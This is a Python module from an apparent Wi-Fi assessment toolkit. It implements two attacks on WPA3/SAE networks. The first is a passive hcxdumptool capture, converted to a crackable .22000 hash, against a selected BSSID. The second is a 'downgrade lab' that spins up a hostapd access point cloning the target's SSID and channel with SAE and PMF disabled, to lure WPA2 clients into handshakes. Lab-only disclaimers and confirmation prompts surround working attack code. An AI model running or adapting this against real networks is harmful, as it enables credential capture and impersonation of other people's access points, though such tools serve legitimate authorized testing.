"""WPA3/SAE passive capture and transition-downgrade lab flows."""

from __future__ import annotations

from datetime import datetime
import os
from pathlib import Path
import shutil
import subprocess
import time

from rich import box
from rich.live import Live
from rich.prompt import Confirm, Prompt
from rich.table import Table

from adapters.system_tools import terminate_process
from app.services.attacks.capture_guard import CaptureGuard, report_interruption, report_scope_expired
from app.safety import sanitize_filename
from app.services.attacks.handshake_engine import (
    pmkid_file_contains_bssid,
    spawn_process,
)
from app.services.runtime_helpers import require_selected_network
from app.ui import BORDER_STYLE, render_playbook_panel
from app.ui.components import safe
from attacks.commands import hcxdumptool_capture, hcxpcapngtool_convert
from config import HANDSHAKE_DIR, TMP_DIR
from wifi.bands import BAND_2GHZ, band_for_channel, is_valid_channel
from wifi.frame_intelligence import summarize_network_security
from wifi.playbook import recommend_assessment

SAE_CAPTURE_SECONDS = 120
SAE_CONVERT_TIMEOUT_SECONDS = 60
SAE_CONVERT_INTERVAL_SECONDS = 15
SAE_DOWNGRADE_WAIT_SECONDS = 30
DEFAULT_SAE_DOWNGRADE_PSK = "wifiangellab"


def sae_hash_matches_target(hash_file: Path, bssid: str) -> bool:
    """Return True only when the converted hash file references the target AP."""
    return pmkid_file_contains_bssid(Path(hash_file), bssid)


def valid_sae_downgrade_channel(channel: int, band: object = None) -> bool:
    """Accept 2.4 GHz (1-14), 5 GHz (32-177) and 6 GHz (with a band hint)."""
    return is_valid_channel(int(channel), band)


def build_sae_downgrade_hostapd_conf(
    *,
    ap_iface: str,
    ssid: str,
    channel: int,
    passphrase: str,
    band: object = None,
) -> str:
    """Build a PSK-only hostapd config that impersonates a transition-mode AP.

    The lab intentionally disables SAE and 802.11w so WPA2-only clients can
    associate; this is a demonstration of downgrade exposure, not a real AP.
    """
    iface = str(ap_iface or "").strip()
    ssid_text = str(ssid or "")
    psk = str(passphrase or "")
    if not iface or any(char.isspace() for char in iface):
        raise ValueError("Invalid AP interface")
    if "\n" in ssid_text or "\r" in ssid_text:
        raise ValueError("Invalid SSID")
    if not 1 <= len(ssid_text.encode("utf-8")) <= 32:
        raise ValueError("SSID must be 1-32 bytes")
    if "\n" in psk or "\r" in psk or not 8 <= len(psk) <= 63:
        raise ValueError("Passphrase must be 8-63 bytes")
    try:
        channel_number = int(channel)
    except (TypeError, ValueError):
        raise ValueError("Invalid channel") from None
    resolved_band = band_for_channel(channel_number, band)
    if not valid_sae_downgrade_channel(channel_number, resolved_band):
        raise ValueError("Channel must be valid for the 2.4, 5 or 6 GHz band")

    hw_mode = "g" if resolved_band == BAND_2GHZ else "a"
    return "\n".join(
        [
            f"interface={iface}",
            "driver=nl80211",
            f"ssid={ssid_text}",
            f"hw_mode={hw_mode}",
            f"channel={channel_number}",
            "wpa=2",
            "wpa_key_mgmt=WPA-PSK",
            f"wpa_passphrase={psk}",
            "rsn_pairwise=CCMP",
            "ieee80211w=0",
            "auth_algs=1",
        ]
    ) + "\n"


def _lock_channel(app, interface: str, channel: int) -> bool:
    result = app.command_runner.set_wireless_channel(interface, channel)
    if getattr(result, "ok", False) or getattr(result, "dry_run", False):
        return True
    app.console.print(
        f"[error]Could not lock {interface} to channel {channel}; module aborted.[/]"
    )
    return False


def _monitor_ready(app, interface: str) -> bool:
    try:
        ready = app.wifi_adapter.is_monitor_mode(interface)
    except (OSError, RuntimeError) as exc:
        app.logger.warning(f"Adapter mode probe failed: {exc}")
        ready = False
    if not ready:
        app.console.print(
            f"[error]{interface} is not in monitor mode. Enable monitor mode for the "
            "capture radio before starting this module.[/]"
        )
    return bool(ready)


def _capture_status_table(elapsed: int, *, found: bool) -> Table:
    table = Table(
        show_header=True,
        header_style="bold magenta",
        box=box.MINIMAL,
        border_style=BORDER_STYLE,
        title="[bold blue]SAE / PMKID capture[/]",
    )
    table.add_column("Elapsed", style="yellow", justify="right")
    table.add_column("Status", style="green")
    table.add_row(
        f"{elapsed}s",
        "[success]Target hash observed (continuing).[/]" if found else "[info]Listening...[/]",
    )
    return table


def run_sae_attack(app) -> None:
    """Passively capture SAE/PMKID material for a WPA3/SAE target."""
    record = require_selected_network(app)
    if not record:
        return
    bssid, network = record
    playbook = recommend_assessment(network)
    render_playbook_panel(app.console, playbook)

    interface = app.interface_name
    if not _monitor_ready(app, interface):
        return

    channel = int(network.get("channel") or 0)
    if channel <= 0:
        app.console.print("[error]Target channel is unknown; rescan before starting.[/]")
        return
    if not _lock_channel(app, interface, channel):
        return

    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    safe_ssid = sanitize_filename(network.get("ssid"), fallback="network")
    HANDSHAKE_DIR.mkdir(parents=True, exist_ok=True)
    pcapng_file = HANDSHAKE_DIR / f"sae_{safe_ssid}_{bssid}_{timestamp}.pcapng"
    hash_file = pcapng_file.with_suffix(".22000")

    if app.command_runner.which("hcxpcapngtool") is None:
        app.console.print(
            "[warning]hcxpcapngtool is not installed; the capture will be kept but no "
            ".22000 hash can be produced. Install hcxtools.[/]"
        )

    def convert_and_verify() -> bool:
        if not pcapng_file.is_file() or pcapng_file.stat().st_size <= 0:
            return False
        try:
            subprocess.run(
                hcxpcapngtool_convert(hash_file, pcapng_file),
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                timeout=SAE_CONVERT_TIMEOUT_SECONDS,
            )
        except (subprocess.TimeoutExpired, OSError) as exc:
            app.logger.error(f"SAE hash conversion failed: {exc}")
            return False
        return sae_hash_matches_target(hash_file, bssid)

    process = None
    matched = False
    start = time.monotonic()
    last_convert = 0.0
    guard = CaptureGuard(app, scope=getattr(app.logger, "scope", None))
    guard.start()
    try:
        process = spawn_process(
            app,
            hcxdumptool_capture(interface, pcapng_file, channel),
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        if process is None:
            app.console.print("[warning]hcxdumptool capture could not start.[/]")
            return
        with Live(refresh_per_second=3) as live:
            while time.monotonic() - start < SAE_CAPTURE_SECONDS:
                elapsed = time.monotonic() - start
                live.update(_capture_status_table(int(elapsed), found=matched))
                if guard.lost():
                    report_interruption(app, guard)
                    break
                if guard.expired():
                    report_scope_expired(app, guard)
                    break
                if process.poll() is not None:
                    app.console.print("\n[warning]hcxdumptool exited before the capture window ended.[/]")
                    break
                if not matched and elapsed - last_convert >= SAE_CONVERT_INTERVAL_SECONDS:
                    last_convert = elapsed
                    matched = convert_and_verify()
                time.sleep(0.25)
    except KeyboardInterrupt:
        app.console.print("\n[bold yellow]SAE capture stopped by user.[/]")
    finally:
        guard.stop()
        terminate_process(process)

    if not matched:
        # One last attempt covers captures written during the final interval.
        matched = convert_and_verify()

    _render_sae_result(
        app,
        network=network,
        bssid=bssid,
        channel=channel,
        pcapng_file=pcapng_file,
        hash_file=hash_file,
        matched=matched,
    )
    app.logger.info("SAE capture completed: %s", "target hash verified" if matched else "no target hash")
    guard.record(
        "sae_capture",
        bssid,
        "verified" if matched else "no-target-hash",
        f"capture {pcapng_file}",
    )
    app.current_menu = "attack"


def _render_sae_result(
    app,
    *,
    network: dict,
    bssid: str,
    channel: int,
    pcapng_file: Path,
    hash_file: Path,
    matched: bool,
) -> None:
    table = Table(
        show_header=True,
        header_style="bold magenta",
        box=box.MINIMAL,
        border_style=BORDER_STYLE,
        title="[bold blue]SAE capture result[/]",
    )
    table.add_column("Target", style="cyan")
    table.add_column("Channel", style="green")
    table.add_column("Capture", style="white")
    table.add_column("Hash", style="white")
    table.add_column("Status", style="green")
    table.add_row(
        f"{safe(network.get('ssid', 'Unknown'))} ({safe(bssid)})",
        str(channel),
        str(pcapng_file),
        str(hash_file),
        "[success]Target SAE/PMKID record verified.[/]" if matched else "[error]No target-matching record.[/]",
    )
    app.console.print(table)
    if not matched:
        app.console.print(
            "[bold yellow]No target-matching SAE/PMKID record was verified. "
            f"The capture was kept at {pcapng_file} for a manual retry.[/]"
        )


def run_sae_downgrade_lab(app) -> None:
    """Demonstrate transition-mode downgrade exposure with a local lab AP."""
    record = require_selected_network(app)
    if not record:
        return
    _bssid, network = record
    summary = summarize_network_security(network)
    if not summary.get("transition_mode"):
        app.console.print(
            "[warning]The downgrade lab requires a transition-mode target (SAE+PSK). "
            "Select a WPA3 transition network first.[/]"
        )
        return

    if shutil.which("hostapd") is None:
        app.console.print(
            "[error]hostapd is not installed. Install it with: sudo apt install hostapd[/]"
        )
        return

    app.console.print(
        "[bold yellow]SAE downgrade lab (authorized lab only)[/]\n"
        "[info]This starts a local PSK-only hostapd AP with the selected SSID and "
        "channel, disables SAE/PMF, and never transmits deauthentication frames. "
        "It does not touch the real target AP. Use it only on equipment you own.[/]"
    )
    if not Confirm.ask("Start the local SAE downgrade lab AP?", default=False):
        return

    ssid = str(network.get("ssid") or "SAE-Lab")
    channel = int(network.get("channel") or 1)
    passphrase = Prompt.ask("Lab PSK (8-63 characters)", default=DEFAULT_SAE_DOWNGRADE_PSK)
    ap_iface = getattr(app, "ap_interface", None) or app.interface_name
    try:
        config_text = build_sae_downgrade_hostapd_conf(
            ap_iface=ap_iface,
            ssid=ssid,
            channel=channel,
            passphrase=passphrase,
            band=network.get("band"),
        )
    except ValueError as exc:
        app.console.print(f"[error]Cannot build lab config: {exc}[/]")
        return

    TMP_DIR.mkdir(parents=True, exist_ok=True)
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    config_path = TMP_DIR / f"sae_downgrade_{timestamp}.conf"
    process = None
    try:
        fd = os.open(config_path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
        with os.fdopen(fd, "w", encoding="utf-8") as handle:
            handle.write(config_text)
        process = spawn_process(
            app,
            ["hostapd", str(config_path)],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        if process is None:
            app.console.print("[warning]hostapd could not start.[/]")
            return
        with Live(refresh_per_second=3) as live:
            start = time.monotonic()
            while time.monotonic() - start < SAE_DOWNGRADE_WAIT_SECONDS:
                table = Table(box=box.MINIMAL, border_style=BORDER_STYLE)
                table.add_column("Elapsed", style="yellow", justify="right")
                table.add_column("Lab AP", style="green")
                table.add_row(f"{int(time.monotonic() - start)}s", f"{ssid} on channel {channel}")
                live.update(table)
                if process.poll() is not None:
                    app.console.print("\n[warning]hostapd exited before the lab window ended.[/]")
                    break
                time.sleep(0.25)
    except KeyboardInterrupt:
        app.console.print("\n[bold yellow]SAE downgrade lab stopped by user.[/]")
    finally:
        terminate_process(process)
        try:
            config_path.unlink()
        except OSError:
            pass

    app.console.print(
        "[info]Watch for WPA2-only clients associating with the lab SSID and completing a "
        "4-way handshake, which demonstrates transition-mode downgrade exposure. "
        "The temporary hostapd config was removed.[/]"
    )
    app.current_menu = "attack"
